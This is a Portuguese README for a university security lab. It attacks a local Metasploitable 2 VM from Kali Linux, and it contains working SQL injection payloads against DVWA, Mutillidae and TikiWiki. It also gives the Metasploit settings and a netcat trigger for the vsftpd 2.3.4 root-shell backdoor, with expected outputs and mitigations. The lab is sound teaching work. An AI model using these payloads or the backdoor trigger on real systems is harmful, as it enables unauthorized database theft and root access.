# SQL Injection Lab — Kali Linux + Metasploitable 2 (VM real)

**Disciplina:** Segurança Computacional — 8º semestre
**Data:** 17/11/2026
**Objetivo:** atender à atividade prática — instalar o Kali Linux, realizar **pelo menos 3
testes de SQL Injection em sites vulneráveis** (3 sites distintos), **utilizar exploits** e
gravar um **vídeo de 5–8 minutos** mostrando os resultados e explicando como foram obtidos.

> **Autorização:** todo o laboratório é **local** e usa alvos intencionalmente vulneráveis
> (Metasploitable 2). Não aponte estes comandos para sistemas externos sem autorização
> escrita.

> **Documentação detalhada em português:** `DOCUMENTACAO_TESTES.md`,
> `DOCUMENTACAO_EXPLOITS.md`, `ROTEIRO_VIDEO.md` e `CHECKLIST_ATIVIDADE.md`.

---

## 1. Arquitetura do laboratório

| Componente | Onde roda | Endereço |
|---|---|---|
| **Kali Linux 2026.3** | VM no Lima (`vz`, `aarch64`) | `192.168.5.15` (rede do Lima) |
| **Metasploitable 2** | VM x86 no **QEMU** (host macOS) | `192.168.5.2` (gateway do host) |
| **Host macOS** | QEMU + Lima | acessa a Metasploitable em `127.0.0.1` |

O QEMU publica as portas da Metasploitable no host:

| Porta no host | Porta na VM | Serviço |
|---|---|---|
| `8081` | `80` | HTTP — **DVWA**, **Mutillidae**, **TikiWiki** |
| `2121` | `21` | FTP — **vsftpd 2.3.4** (backdoor) |
| `6200` | `6200` | shell do backdoor do vsftpd |
| `2222` | `22` | SSH (`msfadmin` / `msfadmin`) |
| `3306` | `3306` | MySQL (opcional; validação das credenciais vazadas) |
| `8181` | `8180` | Tomcat Manager (opcional / fallback) |

A Kali acessa os sites por `http://192.168.5.2:8081/...`; o navegador do macOS acessa por
`http://127.0.0.1:8081/...`. O endereço `192.168.5.2` é o gateway da rede do Lima (o host).

---

## 2. Requisitos da atividade

| Requisito | Status | Evidência |
|---|---|---|
| Instalar o Kali Linux | ✅ | VM `kali` no Lima: Kali Rolling 2026.3, `aarch64`, backend `vz` |
| ≥ 3 testes de SQL Injection em sites vulneráveis | ✅ | **3 sites**: DVWA, Mutillidae e TikiWiki na Metasploitable 2. Ver §5 e `DOCUMENTACAO_TESTES.md` |
| Utilização de exploits | ✅ | **vsftpd 2.3.4 backdoor** com Metasploit: `exploit/unix/ftp/vsftpd_234_backdoor`. Ver §6 e `DOCUMENTACAO_EXPLOITS.md` |
| Vídeo demonstrando a execução | ⏳ (aluno) | Roteiro de **5–8 min** em `ROTEIRO_VIDEO.md`; gravação é uma ação do aluno |
| Mínimo 3 testes / qualidade | ✅ (com extras) | 3 sites distintos + exploit real + bônus local (SQLi→RCE e Tomcat) |

O checklist completo está em `CHECKLIST_ATIVIDADE.md`.

---

## 3. Conteúdo da pasta

| Caminho | Finalidade |
|---|---|
| `README.md` | Este arquivo — como subir e rodar o laboratório |
| `CHECKLIST_ATIVIDADE.md` | Auditoria requisito por requisito |
| `DOCUMENTACAO_TESTES.md` | Write-up dos 3 sites de SQL Injection |
| `DOCUMENTACAO_EXPLOITS.md` | Write-up do exploit vsftpd e dos bônus |
| `ROTEIRO_VIDEO.md` | Roteiro do vídeo de 5–8 min (resultados + narração) |
| `Video.command` | **Roteiro interativo**: cada Enter abre o site/roda o comando do próximo passo |
| `video.md` | Roteiro curto (5 min) com a fala de cada Enter do `Video.command` |
| `scripts/preparar_metasploitable.sh` | Baixa o zip e converte o VMDK para qcow2 (host macOS) |
| `scripts/iniciar_metasploitable.sh` | Sobe a VM Metasploitable no QEMU (host macOS) |
| `scripts/parar_metasploitable.sh` | Para a VM Metasploitable |
| `scripts/executar_testes_metasploitable.sh` | Testes SQLi nos 3 sites (roda na Kali) |
| `scripts/executar_exploit_vsftpd.sh` | Exploit vsftpd 2.3.4 com Metasploit (roda na Kali) |
| `scripts/coletar_resultados.sh` | Coleta tudo em `evidencias/resumo-metasploitable.txt` (host macOS) |
| `scripts/executar_testes.sh` | **Fallback local:** 3 testes + bônus no DVWA da Kali |
| `scripts/executar_exploit.sh` | **Fallback local:** exploit do Tomcat na Kali |
| `scripts/executar_sqli_rce.sh` | **Bônus local:** SQLi → webshell → RCE |
| `evidencias/` | Saídas cruas, dumps e resumo do laboratório |

---

## 4. Primeira execução — preparar e subir a Metasploitable

### 4.1 Requisitos no host

- macOS com **QEMU** (`brew install qemu`).
- Cerca de **8 GB livres** (zip ~825 MB + VMDK + qcow2).
- Kali no Lima funcionando (`limactl list`).

### 4.2 Baixar e converter a VM (só na primeira vez)

```bash
cd /Users/pedro/Documents/8_Semestre/SegurancaComputacional/sql_injection
bash scripts/preparar_metasploitable.sh
```

O script:

1. baixa `metasploitable-linux-2.0.0.zip` do SourceForge (~825 MB);
2. extrai o VMDK;
3. converte para `metasploitable/metasploitable.qcow2` com `qemu-img`.

A conversão pode levar alguns minutos.

### 4.3 Subir a VM

```bash
bash scripts/iniciar_metasploitable.sh
```

O QEMU sobe em modo headless (emulação x86) e publica as portas da tabela §1. O boot pode
levar **1–3 minutos** no Apple Silicon. Acompanhe:

```bash
tail -f metasploitable/qemu.log
```

Teste do host:

```bash
curl -s -o /dev/null -w 'DVWA -> HTTP %{http_code}\n' \
  http://127.0.0.1:8081/dvwa/login.php
```

Quando retornar `HTTP 200`, a VM está pronta. Para parar:

```bash
bash scripts/parar_metasploitable.sh
```

> **Nota:** a Metasploitable 2 é uma VM **x86**; no Apple Silicon ela roda por emulação
> (QEMU TCG), então o boot e as respostas HTTP são mais lentos que em um host x86. Para o
> laboratório de SQLi/exploit isso é suficiente.

---

## 5. Verificar os alvos

Do **macOS**:

```bash
for p in dvwa/login.php mutillidae/index.php tikiwiki/tiki-listpages.php; do
  printf '%-35s HTTP %s\n' "$p" \
    "$(curl -s -o /dev/null -w '%{http_code}' http://127.0.0.1:8081/$p)"
done
nc -vz 127.0.0.1 2121   # FTP
```

Da **Kali** (o alvo é o gateway do host):

```bash
limactl shell kali
curl -s -o /dev/null -w 'DVWA -> HTTP %{http_code}\n' http://192.168.5.2:8081/dvwa/login.php
curl -s -o /dev/null -w 'Mutillidae -> HTTP %{http_code}\n' http://192.168.5.2:8081/mutillidae/index.php
curl -s -o /dev/null -w 'TikiWiki -> HTTP %{http_code}\n' http://192.168.5.2:8081/tikiwiki/tiki-listpages.php
exit
```

Se algum retornar `000`, veja a seção §9 (troubleshooting).

---

## 6. Os 3 testes de SQL Injection

Todos os testes rodam **dentro da Kali**, contra `http://192.168.5.2:8081`.

### 6.1 Site 1 — DVWA (UNION-based)

- **URL:** `http://192.168.5.2:8081/dvwa/`
- **Credenciais:** `admin` / `password`; nível de segurança **low**.
- **Endpoint:** `/dvwa/vulnerabilities/sqli/` (parâmetro `id`).
- **Payload:**

```sql
1' UNION SELECT user,password FROM users-- -
```

**Como rodar (do macOS):**

```bash
limactl shell kali bash -s dvwa < scripts/executar_testes_metasploitable.sh
```

**Resultado esperado:** a página devolve os 5 usuários do DVWA e os hashes MD5
(`admin`, `gordonb`, `1337`, `pablo`, `smithy`). O hash
`5f4dcc3b5aa765d61d8327deb882cf99` corresponde à senha `password`.

**Por que funciona:** o nível low concatena o `id` diretamente em
`SELECT first_name, last_name FROM users WHERE user_id = '$id'`; o `UNION SELECT` usa as
duas colunas da consulta original.

### 6.2 Site 2 — Mutillidae (UNION-based em `user-info.php`)

- **URL:** `http://192.168.5.2:8081/mutillidae/`
- **Endpoint:** `index.php?page=user-info.php` (parâmetros `username` e `password`).
- **Payload (no campo `username`):**

```sql
' UNION SELECT 1,concat(0x424547494e3a,username,0x3a,password,0x3a454e44),3,4,5
FROM owasp10.accounts-- -
```

**Como rodar:**

```bash
limactl shell kali bash -s mutillidae < scripts/executar_testes_metasploitable.sh
```

**Resultado esperado:** a página mostra as contas da tabela `owasp10.accounts`
(usuário, senha e assinatura), delimitadas por `BEGIN:` e `:END` para facilitar a leitura.

**Por que funciona:** a consulta original tem 5 colunas e concatena o `username` sem
parametrização; o `UNION` ocupa as cinco colunas e a segunda aparece como *Username* na
tela.

### 6.3 Site 3 — TikiWiki (error-based em `sort_mode`)

- **URL:** `http://192.168.5.2:8081/tikiwiki/`
- **Endpoint:** `tiki-listpages.php?find='&search=find&sort_mode=1`
- **Vetor:** o parâmetro `sort_mode` (e o `find`) é concatenado na cláusula `ORDER BY`; uma
  aspa simples provoca um **erro de SQL** que exibe o stack trace com a configuração do
  banco (usuário/senha do MySQL).

**Como rodar:**

```bash
limactl shell kali bash -s tikiwiki < scripts/executar_testes_metasploitable.sh
```

**Resultado esperado:** a página de erro contém a consulta SQL e as credenciais do banco
(`dbuser`/`dbpass` ou equivalentes). O Metasploit tem o módulo auxiliar
`auxiliary/admin/tikiwiki/tikidblib` que automatiza esse vazamento.

**Por que funciona:** a versão antiga do TikiWiki no Metasploitable 2 não parametriza o
`sort_mode` e, com `display_errors` habilitado, expõe o erro e a configuração do SGBD.

### 6.4 Rodar os três de uma vez (e salvar a evidência)

No macOS:

```bash
bash scripts/coletar_resultados.sh
```

O script verifica os alvos, roda os três testes na Kali e o exploit, e grava tudo em
`evidencias/resumo-metasploitable.txt`.

---

## 7. Exploit — vsftpd 2.3.4 backdoor (Metasploit)

A Metasploitable 2 expõe o **vsftpd 2.3.4**, versão com um backdoor introduzido no
código-fonte: um nome de usuário terminado em `:)` faz o serviço abrir uma **shell como
root** na porta **6200**.

**Rodar (do macOS):**

```bash
limactl shell kali bash -s < scripts/executar_exploit_vsftpd.sh
```

O script:

1. mostra o banner do FTP;
2. executa `exploit/unix/ftp/vsftpd_234_backdoor` com `RHOSTS=192.168.5.2` e
   `RPORT=2121`;
3. lista a sessão e executa `id`, `hostname`, `uname -a` e `whoami`;
4. salva a evidência em `evidencias/exploit-metasploitable-vsftpd.txt`.

**Resultado esperado:**

```text
[*] Command shell session 1 opened ...
uid=0(root) gid=0(root) groups=0(root)
metasploitable
Linux metasploitable 2.6.24-16-server ...
```

**Manual (opcional):**

```text
use exploit/unix/ftp/vsftpd_234_backdoor
set RHOSTS 192.168.5.2
set RPORT 2121
set PAYLOAD cmd/unix/interact
check
exploit
```

**Prova direta do backdoor (sem Metasploit):**

```bash
printf 'USER test:)\r\nPASS test\r\n' | nc -w 5 192.168.5.2 2121
nc -v 192.168.5.2 6200
```

**Mitigação:** atualizar o vsftpd, não executar serviços como root, desabilitar FTP se não
for necessário e monitorar conexões na porta 6200.

---

## 8. Vídeo (5–8 minutos)

O roteiro completo está em `ROTEIRO_VIDEO.md`. A ideia é **mostrar os resultados** e narrar
**como foram obtidos**, sem digitar tudo ao vivo:

| Tempo | Bloco |
|---|---|
| 0:00–0:35 | Abertura + arquitetura (Kali + Metasploitable real) |
| 0:35–2:05 | DVWA: resultado do UNION e hashes |
| 2:05–3:25 | Mutillidae: resultado do UNION em `user-info.php` |
| 3:25–4:40 | TikiWiki: erro SQL + credenciais do banco |
| 4:40–6:20 | Exploit vsftpd: sessão e `uid=0(root)` |
| 6:20–7:00 | Conclusão e mitigações |

As abas do navegador podem ser preparadas antes da gravação; o terminal da Kali é usado para
o exploit. Se algo falhar ao vivo, use `evidencias/resumo-metasploitable.txt` como fallback.

---

## 9. Troubleshooting

| Sintoma | Causa / solução |
|---|---|
| `qemu-system-i386: command not found` | `brew install qemu` |
| `Address already in use` | Outra VM/serviço usa a porta. `lsof -nP -iTCP:8081 -sTCP:LISTEN`; pare o processo ou altere o hostfwd. |
| VM sobe mas HTTP `000` | Aguarde 2–3 min (emulação x86); confira `metasploitable/qemu.log` e `tail -f metasploitable/serial.log`. |
| `preparar_metasploitable.sh` falha no `unzip` | Baixe de novo; confira o tamanho (~825 MB) e o SHA do SourceForge. |
| DVWA login falha | Use `admin` / `password`. Se necessário, redefina o banco do DVWA na VM (ver docs do Metasploitable). |
| Mutillidae não retorna dados | Confirme o nível de segurança **0 (Hosed)**; o script envia o cookie `security_level=0`. |
| TikiWiki não mostra erro | Tente `/tikiwiki-old/` em vez de `/tikiwiki/`; a versão antiga é a vulnerável. |
| vsftpd sem sessão | Confirme `nc -vz 192.168.5.2 2121` e a porta `6200`; teste o gatilho manual acima. |
| MySQL não acessível | O MySQL pode escutar só em `127.0.0.1` na VM; use SSH (`ssh -p 2222 msfadmin@192.168.5.2`) e rode `mysql` localmente. |
| Kali não alcança `192.168.5.2` | Confirme `limactl list` e a rota; o gateway do Lima é `192.168.5.2`. |
| Quero começar de novo | `bash scripts/parar_metasploitable.sh`; remova `metasploitable/metasploitable.qcow2` e repita §4. |

---

## 10. Fallback local (DVWA + Tomcat dentro da Kali)

Se o QEMU estiver indisponível ou muito lento, o laboratório anterior continua funcional
**dentro da Kali**. Ele é útil como plano B, mas o vídeo deve priorizar a **VM
Metasploitable real** (3 sites + vsftpd).

```bash
# DVWA local (admin/password)
limactl shell kali sudo bash -s < scripts/preparar_alvo.sh

# 3 testes + time-based no DVWA local
limactl shell kali bash -s < scripts/executar_testes.sh

# Bônus SQLi -> webshell -> RCE
limactl shell kali bash -s < scripts/executar_sqli_rce.sh

# Tomcat com credencial fraca + exploit
limactl shell kali sudo bash -s < scripts/preparar_tomcat.sh
limactl shell kali bash -s < scripts/executar_exploit.sh
```

Alvos locais: `http://127.0.0.1/dvwa` e `http://127.0.0.1:8080` (Tomcat). Evidências:
`evidencias/testes-sqli.txt`, `evidencias/sqlmap-users-dump.csv`,
`evidencias/exploit-msf.txt`, `evidencias/sqli-rce.txt`.

> O Tomcat local roda como `root` por uma misconfiguração intencional do script; isso está
> documentado em `DOCUMENTACAO_EXPLOITS.md`.

---

## 11. Evidências

| Arquivo | Conteúdo |
|---|---|
| `evidencias/resumo-metasploitable.txt` | **Resumo principal:** 3 sites SQLi + exploit vsftpd, com payloads e saídas |
| `evidencias/exploit-metasploitable-vsftpd.txt` | Saída do Metasploit contra o vsftpd |
| `evidencias/testes-sqli.txt` | Fallback local: 3 testes + time-based no DVWA da Kali |
| `evidencias/sqlmap-users-dump.csv` | Dump da tabela `users` (fallback local) |
| `evidencias/exploit-msf.txt` | Exploit do Tomcat local (fallback) |
| `evidencias/sqli-rce.txt` | Bônus SQLi → webshell → RCE (fallback local) |

---

## 12. Limpeza

```bash
bash scripts/parar_metasploitable.sh     # para a VM Metasploitable
limactl stop kali                        # para a Kali (mantém estado)
```

Para liberar espaço, remova a VM Metasploitable:

```bash
rm -rf metasploitable/metasploitable.qcow2 metasploitable/extracted
```

O zip original (~825 MB) pode ser mantido para recriar a VM.

---

## 13. Referências

- Kali Linux — <https://www.kali.org/get-kali/>
- Metasploitable 2 — <https://sourceforge.net/projects/metasploitable/>
- Rapid7 — *Metasploitable 2 Exploitability Guide*
- Metasploit Framework — <https://www.metasploit.com/>
- OWASP — SQL Injection e prevenção
- bWAPP — <https://www.itsecgames.com/> (referência de app vulnerável)
- PentesterLab — *From SQLi to Shell*
